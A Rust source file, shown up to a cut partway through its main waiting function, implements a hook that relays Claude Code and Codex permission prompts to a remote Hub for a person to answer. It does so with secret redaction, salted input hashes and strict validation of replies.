//! Letting the person answer a Claude Code permission prompt or question, or a Codex approval
//! request, from the Hub.
//!
//! The `PermissionRequest` hook already told the Hub the session waits (see `coordinate`). Here
//! the hook goes on to register the prompt it is showing and to wait for an answer, all while
//! the dialog stays usable in the session. Codex shows its own prompt only after this hook
//! returns, so there the hook holds the prompt only while nobody is at the computer
//! ([`presence`]), gives it back the moment someone is, and ends before Codex's limit for it.
//! Where it does not hold the prompt it still offers it, and takes it back at once, so the Hub
//! lists it as answered at the computer. Everything the Hub is told about the tool is made on
//! this machine: its name, what to show of it (a command, a path, an address, with secrets
//! redacted), what the person can pick (the host's own "do not ask again" suggestions, a
//! question's options) and a salted hash of the tool input.
//!
//! The Hub is never trusted to compose the answer. The hook prints a decision only for a reply
//! that names this hook's own request id and input hash, and makes it from its own copies: a
//! choice or an option arrives as a position, and the rule that is saved or the label that is
//! returned is the one the host gave this hook. The only words taken from the Hub are what the
//! person typed (a reason with a deny, an answer to a question), bounded and without control
//! characters. Anything else, and every failure, prints the ordinary reply, which carries no
//! decision, so the dialog decides.
use std::path::Path;
use std::time::{Duration, Instant};

use agentscm::hook_relay::REPLY_BYTES;
use agentscm::hub::forge_http::{self, send};
use agentscm::redact::redact_json;
use serde_json::{Value, json};
use sha2::{Digest, Sha256};

mod presence;

/// Opt-in switch for remote Hub answers. Off by default; set to `"1"` to enable.
const OFF_SWITCH: &str = "AGENTSCM_REMOTE_ANSWERS";
/// Test-only way to shorten (never lengthen) the hook's bound.
const BOUND_OVERRIDE: &str = "AGENTSCM_TEST_PERMISSION_BOUND_MS";
/// The host's hook timeout is 12 hours; the hook ends itself a minute earlier.
const HOOK_BOUND: Duration = Duration::from_secs(43_140);
/// A hook that holds the prompt stops asking the Hub this long before the host's limit for it,
/// which the plugin entry states (`--hold-limit`), so its last poll and its release are done
/// half a minute before the host would stop it and the person is never left without a prompt.
const HELD_MARGIN: Duration = Duration::from_secs(40);
/// The most a held hook's call takes past the wait it asks for, and its release in all.
const HELD_CALL_SLACK: Duration = Duration::from_secs(5);
/// The Hub confirms a shown prompt within seconds; a request still unconfirmed this long after
/// the hook started belongs to a run with nobody at a dialog.
const UNCONFIRMED_GIVE_UP: Duration = Duration::from_secs(20);
const POLL_SECONDS: u64 = 25;
const CALL_TIMEOUT: Duration = Duration::from_secs(30);
const RETRY_PAUSE: Duration = Duration::from_secs(5);
/// The longest pause between tries while the Hub cannot be reached.
const MAX_RETRY_PAUSE: Duration = Duration::from_secs(60);
/// The least time between two offers of the same prompt to a Hub that forgot its request, so a
/// Hub that keeps forgetting ends the hook.
const AGAIN_PAUSE: Duration = Duration::from_secs(60);
const MAX_SESSION_BYTES: usize = 1024;
const MAX_AGENT_ID_BYTES: usize = 128;
const MAX_TOOL_BYTES: usize = 128;
/// Characters of the display sent; the Hub cuts at the same bound. Room for a long tool input
/// (a brief for a new session, a message to send), which the person reads in full before allowing.
const MAX_DISPLAY_CHARS: usize = 20_000;
const MAX_SUMMARY_CHARS: usize = 200;
/// Unshown parts a request names, and the characters sent of each name; the Hub's bounds.
const MAX_UNSHOWN: usize = 16;
const MAX_UNSHOWN_CHARS: usize = 64;
/// The unshown part of a request that has an input and nothing to show of it.
const WHOLE_INPUT: &str = "the request's input";
/// Input fields that name what a call is about, in the order tried.
const TITLE_FIELDS: [&str; 4] = ["title", "name", "subject", "description"];
/// What the model sees when the person denies from the Hub with nothing typed.
const DENY_MESSAGE: &str = "Denied from the AgentSCM Hub by its person.";
/// What goes before the reason the person typed with a deny.
const DENY_WITH_REASON: &str = "Denied from the AgentSCM Hub by its person, who says:";
/// The host's tool for asking the person a question.
const QUESTION_TOOL: &str = "AskUserQuestion";
/// How many of the host's suggestions are offered with Allow, how many questions and options one
/// prompt may have, and the characters sent of a question, an option or what a choice saves.
const MAX_CHOICES: usize = 8;
const MAX_QUESTIONS: usize = 4;
const MAX_OPTIONS: usize = 8;
const MAX_OFFER_CHARS: usize = 500;
/// Characters taken of what the person typed on the Hub: a reason with a deny, or an answer.
const MAX_TYPED_CHARS: usize = 2000;
const HASH_DOMAIN: &[u8] = b"agentscm.permission.v1\0";

/// How the host says it was started, to every hook it runs.
const ENTRYPOINT: &str = "CLAUDE_CODE_ENTRYPOINT";

/// Whether this hook call should offer its prompt to the Hub.
pub(super) fn applies(agent: &str, client_connection: bool, payload: &Value) -> bool {
    let env = |name: &str| std::env::var(name).ok();
    applies_with(
        agent,
        client_connection,
        payload,
        env(OFF_SWITCH).as_deref(),
    ) && asker_fits(agent, payload, env(ENTRYPOINT).as_deref())
}

/// Whether the host shows its own prompt only after this hook returns, so that waiting hides
/// the prompt from a person at the computer. Codex awaits the hook first; Claude Code shows its
/// dialog beside it.
fn holds_prompt(agent: &str) -> bool {
    agent == "codex"
}

/// Whether the prompt's asker can be offered: the lead always; a subagent only with an id the
/// Hub takes, and in Claude Code only where its dialog is on screen while this hook waits. A
/// host that holds its prompt never has a subagent's held ([`may_hold`]), so there it is only
/// listed.
fn asker_fits(agent: &str, payload: &Value, entrypoint: Option<&str>) -> bool {
    match payload["agent_id"].as_str() {
        None | Some("") => true,
        Some(_) => {
            agent_id_of(payload).is_some() && (holds_prompt(agent) || asks_its_app(entrypoint))
        }
    }
}

/// Whether this hook may hold a prompt its host shows only after the hook returns: never for a
/// subagent, whose request names the session it runs in. A subagent's type with no id would
/// otherwise read as the lead's prompt.
fn may_hold(agent: &str, payload: &Value) -> bool {
    let named = |key: &str| payload[key].as_str().is_some_and(|text| !text.is_empty());
    holds_prompt(agent) && !named("agent_id") && !named("agent_type")
}

/// Whether the host asks an app for permission while this hook still waits, so a subagent's
/// dialog is on screen meanwhile. Measured: started by an app or an SDK (`claude-desktop`,
/// `sdk-cli`) the host sends the app its request as the hook starts. In a terminal (`cli`) it
/// shows a subagent's dialog only after the hook returns, so waiting there would hide the prompt
/// from the person at the keyboard; that prompt is left to the session. A host this does not
/// know is taken to ask its app: if it does not, the request is never confirmed and the hook
/// gives up after [`UNCONFIRMED_GIVE_UP`].
fn asks_its_app(entrypoint: Option<&str>) -> bool {
    entrypoint.is_some_and(|entry| !matches!(entry.trim(), "" | "cli"))
}

/// Everything but the asker: see [`applies`] for a subagent's prompt.
fn applies_with(
    agent: &str,
    client_connection: bool,
    payload: &Value,
    switch: Option<&str>,
) -> bool {
    matches!(agent, "claude" | "codex")
        && client_connection
        && switch.is_some_and(|value| value.trim() == "1")
        && payload["hook_event_name"] == "PermissionRequest"
        && tool_of(payload).is_some()
        && session_of(payload).is_some()
}

fn session_of(payload: &Value) -> Option<&str> {
    payload["session_id"].as_str().filter(|id| {
        (1..=MAX_SESSION_BYTES).contains(&id.len()) && !id.chars().any(char::is_control)
    })
}

/// The tool the prompt is for. The host's question tool is one of them.
fn tool_of(payload: &Value) -> Option<&str> {
    payload["tool_name"].as_str().filter(|tool| {
        (1..=MAX_TOOL_BYTES).contains(&tool.len())
            && tool
                .bytes()
                .all(|b| b.is_ascii_alphanumeric() || matches!(b, b'_' | b'.' | b':' | b'-'))
    })
}

/// Named the way the Hub records the asker: a subagent's id, or none for the lead.
fn agent_id_of(payload: &Value) -> Option<&str> {
    payload["agent_id"].as_str().filter(|id| {
        (1..=MAX_AGENT_ID_BYTES).contains(&id.len()) && !id.chars().any(char::is_control)
    })
}

/// What the person is shown of the tool request, and what of it they are not shown. They may
/// allow it either way: the request is their own agent's, and the page says what is missing.
#[derive(Debug, Default, PartialEq, Eq)]
struct Display {
    text: String,
    /// Characters the text had before it was cut to the bound; none when it was not cut.
    cut_from: Option<usize>,
    /// Secrets replaced in the text.
    redacted: usize,
    /// Parts of the request the text leaves out, by name.
    unshown: Vec<String>,
    /// The change itself (an edit's content) is not part of the text.
    content_hidden: bool,
}

/// One text for the person: the command in full for a shell, the path for an edit (never its
/// content), the address for a fetch, and the input of any other tool, all with secrets redacted.
fn display_line(tool: &str, input: &Value, cwd: &str) -> Display {
    let field = |key: &str| input[key].as_str();
    let relative = |path: &str| -> String {
        match Path::new(path).strip_prefix(cwd) {
            Ok(inside) if !cwd.is_empty() && !inside.as_os_str().is_empty() => {
                inside.display().to_string()
            }
            _ => path.to_owned(),
        }
    };
    let with_path = |main: &str| match field("path") {
        Some(path) => format!("{main} in {}", relative(path)),
        None => main.to_owned(),
    };
    let text = |text: Option<String>| text.map(Value::String);
    // What is shown of each tool, and `covered`: the input's fields that this shows or that
    // change nothing a person decides on. Any other field present is named as unshown (for a
    // shell command, a sandbox override). With no `covered` no field is named: the whole input
    // is shown, or `content_hidden` already says the change is not.
    let (mut shown, covered, content_hidden) = match tool {
        "Bash" => (
            text(command_line(input)),
            Some(&["command", "description", "timeout", "run_in_background"][..]),
            false,
        ),
        // Codex's edit: the files its patch names, never what it writes to them.
        "apply_patch" => {
            let files: Vec<String> = patch_files(input)
                .iter()
                .map(|(does, file)| format!("{does}: {file}"))
                .collect();
            (
                text(Some(files.join("\n")).filter(|files| !files.is_empty())),
                None,
                true,
            )
        }
        "Edit" | "Write" | "MultiEdit" | "NotebookEdit" => (
            text(field("file_path").or(field("notebook_path")).map(relative)),
            None,
            true,
        ),
        "Read" => (
            text(field("file_path").map(relative)),
            Some(&["file_path", "offset", "limit", "pages"][..]),
            false,
        ),
        "Glob" | "Grep" => (
            text(field("pattern").map(with_path)),
            Some(&["pattern", "path"][..]),
            false,
        ),
        "WebFetch" => (
            text(field("url").map(|url| shaped_url(url).0)),
            Some(&["url"][..]),
            false,
        ),
        "WebSearch" => (
            text(field("query").map(str::to_owned)),
            Some(&["query"][..]),
            false,
        ),
        _ if input.is_null() => (None, None, false),
        // Any other tool, a subagent's start and an MCP server's tools included: its whole
        // input, as indented JSON below, unless it names secret files: then only their paths,
        // as for an edit.
        _ => {
            let secret = agentscm::secret_files::tool_input_paths(Some(input));
            if secret.is_empty() {
                (Some(input.clone()), None, false)
            } else {
                (text(Some(secret.join("\n"))), None, true)
            }
        }
    };
    let mut unshown: Vec<String> = match (covered, input.as_object()) {
        (Some(covered), Some(map)) => map
            .keys()
            .filter(|key| !covered.contains(&key.as_str()))
            .cloned()
            .collect(),
        _ => Vec::new(),
    };
    if tool == "WebFetch"
        && let Some(url) = field("url")
    {
        unshown.extend(shaped_url(url).1.into_iter().map(str::to_owned));
    }
    // The same redaction as everything else that leaves this machine. It can hide the very part
    // that matters (`TOKEN=$(…)`), so the person is told how many secrets were replaced.
    let mut redacted = shown.as_mut().map_or(0, redact_json);
    let shown = shown
        .and_then(|value| match value {
            Value::String(text) => Some(text),
            other => serde_json::to_string_pretty(&other).ok(),
        })
        .filter(|text| !text.trim().is_empty());
    // With nothing to show of a request that has an input, the person sees only the tool and
    // is told that the input is not shown.
    if shown.is_none() && input.as_object().is_some_and(|map| !map.is_empty()) {
        unshown = vec![WHOLE_INPUT.to_owned()];
    }
    let shown = shown.unwrap_or_else(|| tool.to_owned());
    let (unshown, in_names) = named(unshown);
    redacted += in_names;
    let chars = shown.chars().count();
    let cut = chars > MAX_DISPLAY_CHARS;
    Display {
        text: if cut {
            shown.chars().take(MAX_DISPLAY_CHARS).collect()
        } else {
            shown
        },
        cut_from: cut.then_some(chars),
        redacted,
        unshown,
        content_hidden,
    }
}

/// A shell call's command: one string, or the words of one (Codex may send either), each word
/// quoted the way a shell would need it, so the person reads what will run.
fn command_line(input: &Value) -> Option<String> {
    let plain = |word: &str| {
        !word.is_empty()
            && word
                .chars()
                .all(|c| c.is_ascii_alphanumeric() || "-_./=:,+@%".contains(c))
    };
    match &input["command"] {
        Value::String(command) => Some(command.clone()),
        Value::Array(words) => Some(
            words
                .iter()
                .map(|word| match word.as_str() {
                    Some(word) if plain(word) => word.to_owned(),
                    Some(word) => format!("'{}'", word.replace('\'', "'\\''")),
                    None => word.to_string(),
                })
                .collect::<Vec<_>>()
                .join(" "),
        ),
        _ => None,
    }
}

/// What a Codex patch does to which file, one pair per header: (`Update File`, `src/a.rs`).
fn patch_files(input: &Value) -> Vec<(&str, &str)> {
    let patch = input.as_str().or_else(|| input["command"].as_str());
    patch
        .into_iter()
        .flat_map(str::lines)
        .filter_map(|line| {
            let header = super::PATCH_HEADERS
                .iter()
                .find(|header| line.starts_with(**header))?;
            let does = header.trim_start_matches("*** ").trim_end_matches(": ");
            Some((does, line[header.len()..].trim()))
        })
        .collect()
}

/// The names of what is not shown, as they leave the machine: at most [`MAX_UNSHOWN`], each a
/// short line with secrets redacted like the display's. Also returns how many were replaced.
fn named(mut names: Vec<String>) -> (Vec<String>, usize) {
    if names.len() > MAX_UNSHOWN {
        let more = names.len() - (MAX_UNSHOWN - 1);
        names.truncate(MAX_UNSHOWN - 1);
        names.push(format!("and {more} more"));
    }
    let mut names = Value::from(names);
    let redacted = redact_json(&mut names);
    let names = names
        .as_array()
        .into_iter()
        .flatten()
        .filter_map(Value::as_str)
        .map(|name| name.chars().take(MAX_UNSHOWN_CHARS).collect())
        .collect();
    (names, redacted)
}

/// One plain line saying what the call does, for a person who is not looking at the session:
/// "run a shell command: Publish the crate", "use start session (ccd_session): Fix the login".
/// A label beside the display, never a replacement for it; secrets are redacted like the display's.
fn summary(tool: &str, input: &Value) -> String {
    let field = |key: &str| {
        input[key]
            .as_str()
            .map(str::trim)
            .filter(|text| !text.is_empty())
    };
    let file = |key: &str| {
        field(key).and_then(|path| Path::new(path).file_name()?.to_str().map(str::to_owned))
    };
    let (what, about) = match tool {
        "Bash" => (
            "run a shell command".to_owned(),
            field("description").map(str::to_owned),
        ),
        "apply_patch" => {
            let names: Vec<&str> = patch_files(input)
                .into_iter()
                .filter_map(|(_, file)| Path::new(file).file_name()?.to_str())
                .collect();
            (
                "change files".to_owned(),
                Some(names.join(", ")).filter(|names| !names.is_empty()),
            )
        }
        "Edit" | "MultiEdit" => ("edit a file".to_owned(), file("file_path")),
        "NotebookEdit" => ("edit a notebook".to_owned(), file("notebook_path")),
        "Write" => ("write a file".to_owned(), file("file_path")),
        "Read" => ("read a file".to_owned(), file("file_path")),
        "Glob" | "Grep" => (
            "search files".to_owned(),
            field("pattern").map(str::to_owned),
        ),
        "WebFetch" => (
            "fetch a web page".to_owned(),
            field("url").map(|url| shaped_url(url).0),
        ),
        "WebSearch" => (
            "search the web".to_owned(),
            field("query").map(str::to_owned),
        ),
        "Task" | "Agent" => (
            "start a subagent".to_owned(),
            field("description").map(str::to_owned),
        ),
        QUESTION_TOOL => (
            "ask you a question".to_owned(),
            input["questions"][0]["question"]
                .as_str()
                .map(str::to_owned),
        ),
        _ => {
            // An MCP tool is `mcp__<server>__<tool>`; its words read better without underscores.
            let what = match tool
                .strip_prefix("mcp__")
                .and_then(|rest| rest.split_once("__"))
            {
                Some((server, name)) => format!("use {} ({server})", name.replace('_', " ")),
                None => format!("use {tool}"),
            };
            let about = TITLE_FIELDS.iter().find_map(|key| field(key));
            (what, about.map(str::to_owned))
        }
    };
    let line = match about {
        Some(about) => format!("{what}: {about}"),
        None => what,
    };
    one_line(&line, MAX_SUMMARY_CHARS)
}

/// A label as it leaves the machine: one line, secrets redacted like the display's, at most
/// `max` characters. Not `ThirdPartyText`: it runs on the client and redacts secrets.
fn one_line(text: &str, max: usize) -> String {
    let mut line = Value::String(text.split_whitespace().collect::<Vec<_>>().join(" "));
    redact_json(&mut line);
    let line = line.as_str().unwrap_or_default();
    if line.chars().count() <= max {
        return line.to_owned();
    }
    let kept: String = line.chars().take(max - 1).collect();
    format!("{kept}…")
}

/// What the person can pick beyond a plain allow or deny, read on this machine from the host's
/// own hook input. An answer from the Hub names one of these by position only: the rule that is
/// saved and the input that is returned are this hook's own copies.
#[derive(Debug, Default, PartialEq, Eq)]
struct Offer {
    /// The host's suggestions that can go with an allow: each one's position in
    /// `permission_suggestions`, what it is called, and exactly what it saves and where.
    choices: Vec<(usize, &'static str, String)>,
    /// The questions of a question prompt, as the host wrote them.
    questions: Vec<Asked>,
}

#[derive(Debug, PartialEq, Eq)]
struct Asked {
    question: String,
    header: String,
    /// Each option's label and description.
    options: Vec<(String, String)>,
    multiple: bool,
}

/// `None` for a question prompt whose questions are not in the shape the host documents: it
/// could not be answered, so it is left to the session.
fn offer(tool: &str, payload: &Value) -> Option<Offer> {
    let choices = payload["permission_suggestions"]
        .as_array()
        .map_or_else(Vec::new, |all| {
            all.iter()
                .enumerate()
                .filter_map(|(index, suggestion)| {
                    let (label, saves) = choice(suggestion)?;
                    Some((index, label, saves))
                })
                .take(MAX_CHOICES)
                .collect()
        });
    let questions = if tool == QUESTION_TOOL {
        asked(&payload["tool_input"])?
    } else {
        Vec::new()
    };
    Some(Offer { choices, questions })
}

/// What one of the host's suggestions is called, and exactly what it saves and where. `None` for
/// a kind this hook cannot describe, which is then not offered: a button must say what it does.
fn choice(suggestion: &Value) -> Option<(&'static str, String)> {
    let text = |key: &str| suggestion[key].as_str();
    let kept = match text("destination")? {
        "session" => "for this session only",
        "localSettings" => "in this checkout's local settings (.claude/settings.local.json)",
        "projectSettings" => "in this project's shared settings (.claude/settings.json)",
        "userSettings" => "in your user settings (~/.claude/settings.json)",
        _ => return None,
    };
    let (label, what) = match text("type")? {
        "addRules" if text("behavior") == Some("allow") => {
            let rules = suggestion["rules"]
                .as_array()
                .filter(|rules| !rules.is_empty())?;
            let rules: Option<Vec<String>> = rules
                .iter()
                .map(|rule| {
                    let tool = rule["toolName"].as_str()?;
                    Some(match rule["ruleContent"].as_str() {
                        Some(content) => format!("{tool}({content})"),
                        None => tool.to_owned(),
                    })
                })
                .collect();
            (
                "Allow, and do not ask again for this",
                format!("the rule {}", rules?.join(", ")),
            )
        }
        "addDirectories" => {
            let folders = suggestion["directories"]
                .as_array()
                .filter(|folders| !folders.is_empty())?;
            let folders: Option<Vec<&str>> = folders.iter().map(Value::as_str).collect();
            (
                "Allow, and allow access to the folder",
                format!("access to {}", folders?.join(", ")),
            )
        }
        "setMode" if text("mode") == Some("acceptEdits") => (
            "Allow, and accept edits without asking",
            "accept edits mode".to_owned(),
        ),
        _ => return None,
    };
    // The person must read all of what they save. A description that redaction, the cut or a
    // line break changed says less than the rule holds, so that suggestion is not offered.
    let saves = format!("{what}, {kept}");
    let hidden = saves
        .chars()
        .any(|c| c.is_control() || (c.is_whitespace() && c != ' '));
    (!hidden && one_line(&saves, MAX_OFFER_CHARS) == saves).then_some((label, saves))
}

fn asked(input: &Value) -> Option<Vec<Asked>> {
    let filled = |value: &Value| {
        value
            .as_str()
            .filter(|text| !text.trim().is_empty())
            .map(str::to_owned)
    };
    let questions = input["questions"]
        .as_array()
        .filter(|all| (1..=MAX_QUESTIONS).contains(&all.len()))?;
    // Answers go back keyed by the question's text, so two questions cannot share one.
    let texts: Vec<&Value> = questions.iter().map(|q| &q["question"]).collect();
    if texts
        .iter()
        .enumerate()
        .any(|(n, text)| texts[..n].contains(text))
    {
        return None;
    }
    questions
        .iter()
        .map(|question| {
            let options = question["options"]
                .as_array()
                .filter(|all| (1..=MAX_OPTIONS).contains(&all.len()))?;
            let options: Option<Vec<(String, String)>> = options
                .iter()
                .map(|option| {
                    let description = option["description"].as_str().unwrap_or_default();
                    Some((filled(&option["label"])?, description.to_owned()))
                })
                .collect();
            Some(Asked {
                question: filled(&question["question"])?,
                header: question["header"].as_str().unwrap_or_default().to_owned(),
                options: options?,
                multiple: question["multiSelect"].as_bool().unwrap_or(false),
            })
        })
        .collect()
}

/// The offer as the Hub is told it: labels for the person's page, redacted and cut like every
/// other label. Positions stay those of [`Offer`].
fn offer_fields(offer: &Offer, body: &mut Value) {
    let text = |text: &str| one_line(text, MAX_OFFER_CHARS);
    if !offer.choices.is_empty() {
        body["choices"] = offer
            .choices
            .iter()
            .map(|(_, label, saves)| json!({"label": label, "saves": saves}))
            .collect();
    }
    if !offer.questions.is_empty() {
        body["questions"] = offer
            .questions
            .iter()
            .map(|asked| {
                let options: Vec<Value> = asked
                    .options
                    .iter()
                    .map(|(label, description)| {
                        json!({"label": text(label), "description": text(description)})
                    })
                    .collect();
                json!({
                    "question": text(&asked.question),
                    "header": text(&asked.header),
                    "options": options,
                    "multiple": asked.multiple,
                })
            })
            .collect();
    }
}

/// `scheme://host/path` without userinfo, query or fragment, and the names of the parts dropped.
fn shaped_url(url: &str) -> (String, Vec<&'static str>) {
    let Some((scheme, rest)) = url.split_once("://") else {
        return (url.to_owned(), Vec::new());
    };
    let cut = rest.find(['?', '#']).unwrap_or(rest.len());
    let (rest, tail) = rest.split_at(cut);
    let (authority, path) = rest.split_at(rest.find('/').unwrap_or(rest.len()));
    let (sign_in, host) = match authority.rfind('@') {
        Some(at) => (true, &authority[at + 1..]),
        None => (false, authority),
    };
    let dropped = [
        (sign_in, "the address's sign-in part"),
        (tail.starts_with('?'), "the address's query"),
        (tail.contains('#'), "the address's fragment"),
    ];
    (
        format!("{scheme}://{host}{path}"),
        dropped
            .into_iter()
            .filter_map(|(was, name)| was.then_some(name))
            .collect(),
    )
}

/// Binds a request to this process's prompt: the salt stays here, so the Hub can neither guess
/// the input from the hash nor answer for another prompt.
fn input_hash(
    salt: &[u8; 16],
    session: &str,
    agent_id: Option<&str>,
    tool: &str,
    input: &Value,
) -> String {
    let mut hasher = Sha256::new();
    hasher.update(HASH_DOMAIN);
    hasher.update(salt);
    for part in [
        session,
        "\0",
        agent_id.unwrap_or_default(),
        "\0",
        tool,
        "\0",
    ] {
        hasher.update(part.as_bytes());
    }
    hasher.update(serde_json::to_vec(input).unwrap_or_default());
    agentscm::store::hex_encode(&hasher.finalize())
}

/// What the person decided, as the Hub reports it. A choice and an option are positions in this
/// hook's own [`Offer`]; only typed text is the Hub's to send.
#[derive(Clone, Debug, PartialEq, Eq)]
enum Answer {
    Allow,
    /// Allow, with one of the offered choices.
    AllowWith(usize),
    /// The answers to a question prompt, one per question.
    Answers(Vec<Picked>),
    /// Deny, with what the person typed for the agent, if anything.
    Deny(Option<String>),
}

#[derive(Clone, Debug, PartialEq, Eq)]
enum Picked {
    Options(Vec<usize>),
    Text(String),
}

/// Text the person typed on the Hub for the agent, bounded here too: no control characters but
/// line breaks, and at most [`MAX_TYPED_CHARS`]. `None` when nothing is left or it is longer.
fn typed(text: &str) -> Option<String> {
    let text: String = text
        .chars()
        .filter(|c| *c == '\n' || !c.is_control())
        .collect();
    let text = text.trim();
    (!text.is_empty() && text.chars().count() <= MAX_TYPED_CHARS).then(|| text.to_owned())
}

fn picked(answer: &Value) -> Option<Picked> {
    if !only_keys(answer, &["options", "text"]) {
        return None;
    }
    match (answer.get("options"), answer.get("text")) {
        (Some(options), None) => options
            .as_array()
            .filter(|all| !all.is_empty())?
            .iter()
            .map(|option| usize::try_from(option.as_u64()?).ok())
            .collect::<Option<Vec<_>>>()
            .map(Picked::Options),
        (None, Some(text)) => typed(text.as_str()?).map(Picked::Text),
        _ => None,
    }
}

/// The decision this hook prints for an answer, made from its own copies of what was offered:
/// the host's own suggestion for a choice, the host's own questions and labels for answers. The
/// only words from the Hub are what the person typed. `None` when the answer does not fit this
/// prompt, which leaves it to the session.
fn decision_output(answer: &Answer, offer: &Offer, payload: &Value) -> Option<Value> {
    let question = !offer.questions.is_empty();
    let decision = match answer {
        // A question is answered, never just allowed: the host needs its answers.
        Answer::Allow if !question => json!({"behavior": "allow"}),
        Answer::AllowWith(choice) if !question => {
            let (index, ..) = offer.choices.get(*choice)?;
            let saved = payload["permission_suggestions"].get(*index)?;
            json!({"behavior": "allow", "updatedPermissions": [saved]})
        }
        Answer::Answers(picked) if question && picked.len() == offer.questions.len() => {
            let mut answers = serde_json::Map::new();
            for (asked, picked) in offer.questions.iter().zip(picked) {
                let answer = match picked {
                    Picked::Text(text) => text.clone(),
                    Picked::Options(options) => {
                        if options.len() > 1 && !asked.multiple {
                            return None;
                        }
                        let labels: Option<Vec<&str>> = options
                            .iter()
                            .map(|option| {
                                asked.options.get(*option).map(|(label, _)| label.as_str())
                            })
                            .collect();
                        labels?.join(", ")
                    }
                };
                answers.insert(asked.question.clone(), Value::String(answer));
            }
            // The whole input again, as the host asks, with the answers added.
            let mut input = payload["tool_input"].clone();
            input
                .as_object_mut()?
                .insert("answers".to_owned(), Value::Object(answers));
            json!({"behavior": "allow", "updatedInput": input})
        }
        Answer::Deny(None) => json!({"behavior": "deny", "message": DENY_MESSAGE}),
        Answer::Deny(Some(reason)) => {
            json!({"behavior": "deny", "message": format!("{DENY_WITH_REASON} {reason}")})
        }
        _ => return None,
    };
    Some(
        json!({"hookSpecificOutput": {"hookEventName": "PermissionRequest", "decision": decision}}),
    )
}

/// What a reply to register or poll means for the hook.
#[derive(Debug, PartialEq, Eq)]
enum Step {
    Wait {
        unconfirmed: bool,
    },
    Decide(Answer),
    /// A busy or unreachable Hub: try again shortly, for as long as the hook waits.
    Retry,
    /// The Hub no longer knows this hook's agent token, which this computer may have renewed.
    Renew,
    /// The Hub does not know the request: it restarted since it was registered.
    Again,
    Stop,
}

fn only_keys(reply: &Value, allowed: &[&str]) -> bool {
    reply
        .as_object()
        .is_some_and(|map| map.keys().all(|key| allowed.contains(&key.as_str())))
}

fn is_request_id(id: &str) -> bool {
    (1..=64).contains(&id.len()) && id.bytes().all(|b| b.is_ascii_hexdigit())
}

/// The request id of a registration whose reply echoes this hook's hash, and whether the Hub
/// still waits for the host to confirm the prompt.
fn registered(reply: Option<(u16, Value)>, hash: &str) -> Option<(String, bool)> {
    let (200, reply) = reply? else {
        return None;
    };
    if !only_keys(&reply, &["request_id", "input_hash", "state"]) || reply["input_hash"] != hash {
        return None;
    }
    let id = reply["request_id"]
        .as_str()
        .filter(|id| is_request_id(id))?;
    match reply["state"].as_str()? {
        "pending" => Some((id.to_owned(), false)),
        "unconfirmed" => Some((id.to_owned(), true)),
        _ => None,
    }
}

/// The answer in an answered reply: `allow` or `deny`, and at most what goes with it (a typed
/// reason with a deny; with an allow one choice, or the answers to a question). Anything else is
/// no answer.
fn answer_in(reply: &Value) -> Option<Answer> {
    let extra = |key: &str| reply.get(key).filter(|value| !value.is_null());
    let (reason, choice, answers) = (extra("reason"), extra("choice"), extra("answers"));
    match (reply["decision"].as_str()?, reason, choice, answers) {
        ("deny", None, None, None) => Some(Answer::Deny(None)),
        ("deny", Some(reason), None, None) => Some(Answer::Deny(Some(typed(reason.as_str()?)?))),
        ("allow", None, None, None) => Some(Answer::Allow),
        ("allow", None, Some(choice), None) => {
            Some(Answer::AllowWith(usize::try_from(choice.as_u64()?).ok()?))
        }
        ("allow", None, None, Some(answers)) => answers
            .as_array()?
            .iter()
            .map(picked)
            .collect::<Option<Vec<_>>>()
            .map(Answer::Answers),
        _ => None,
    }
}

/// Accepts a decision only from a 200 reply for this hook's own request id and hash, with exactly
/// one answer this hook knows and nothing else in it.
fn classify(reply: Option<(u16, Value)>, id: &str, hash: &str) -> Step {
    let Some((status, reply)) = reply else {
        return Step::Retry;
    };
    match status {
        200 => {}
        // 502 and 504 are a proxy in front of a Hub that is being replaced.
        429 | 502 | 503 | 504 => return Step::Retry,
        401 => return Step::Renew,
        404 => return Step::Again,
        _ => return Step::Stop,
    }
    const KEYS: [&str; 7] = [
        "request_id",
        "input_hash",
        "state",
        "decision",
        "reason",
        "choice",
        "answers",
    ];
    if !only_keys(&reply, &KEYS) || reply["request_id"] != id || reply["input_hash"] != hash {
        return Step::Stop;
    }
    match (reply["state"].as_str(), reply["decision"].is_null()) {
        (Some("pending"), true) => Step::Wait { unconfirmed: false },
        (Some("unconfirmed"), true) => Step::Wait { unconfirmed: true },
        (Some("answered"), false) => answer_in(&reply).map_or(Step::Stop, Step::Decide),
        _ => Step::Stop,
    }
}

struct Hub {
    client: reqwest::Client,
    base: String,
    repo: String,
    token: String,
}

impl Hub {
    /// `None` when the call failed in transit; the reply otherwise, whatever its status.
    async fn post(&self, route: &str, body: &Value) -> Option<(u16, Value)> {
        self.post_within(route, body, CALL_TIMEOUT).await
    }

    async fn post_within(
        &self,
        route: &str,
        body: &Value,
        timeout: Duration,
    ) -> Option<(u16, Value)> {
        let mut url = reqwest::Url::parse(&format!("{}{route}", self.base)).ok()?;
        url.query_pairs_mut().append_pair("repo", &self.repo);
        let request = self
            .client
            .post(url)
            .header(reqwest::header::CONTENT_TYPE, "application/json")
            .bearer_auth(&self.token)
            .body(serde_json::to_vec(body).ok()?)
            .timeout(timeout);
        send(request, REPLY_BYTES).await.ok()
    }
}

/// How long the hook waits: for a held prompt, up to [`HELD_MARGIN`] before the host's limit.
fn bound(held_for: Option<Duration>) -> Duration {
    let bound = held_for.map_or(HOOK_BOUND, |limit| limit.saturating_sub(HELD_MARGIN));
    std::env::var(BOUND_OVERRIDE)
        .ok()
        .and_then(|ms| ms.parse::<u64>().ok())
        .map_or(bound, |ms| bound.min(Duration::from_millis(ms)))
}

fn parent() -> u32 {
    #[cfg(unix)]
    {
        std::os::unix::process::parent_id()
    }
    #[cfg(not(unix))]
    {
        0
    }
}

/// The harness that started this hook is gone (a closed terminal), so nobody waits for it.
fn parent_gone(started_under: u32) -> bool {
    cfg!(unix) && parent() != started_under
}

/// Registers the prompt with the Hub and waits for the person's decision. Returns the decision
/// to print, or `fallback` (the ordinary reply, with no decision) on any failure, timeout or
/// when the session moved on.
pub(super) async fn await_answer(
    agent: &str,
    payload: &Value,
    started: Instant,
    fallback: Value,
    hold_limit: Option<Duration>,
) -> Value {
    run(agent, payload, started, hold_limit)
        .await
        .unwrap_or(fallback)
}

async fn run(
    agent: &str,
    payload: &Value,
    started: Instant,
    hold_limit: Option<Duration>,
) -> Option<Value> {
    let started_under = parent();
    // Waiting would hide the prompt from a person at the computer: it is theirs at once, also
    // where the computer cannot say whether anyone is there, and always for a subagent. The Hub
    // still lists it, as answered at the computer. An entry that does not state the host's limit
    // for this hook (one written before the hook held prompts) may be stopped at any time, so
    // its hook never holds.
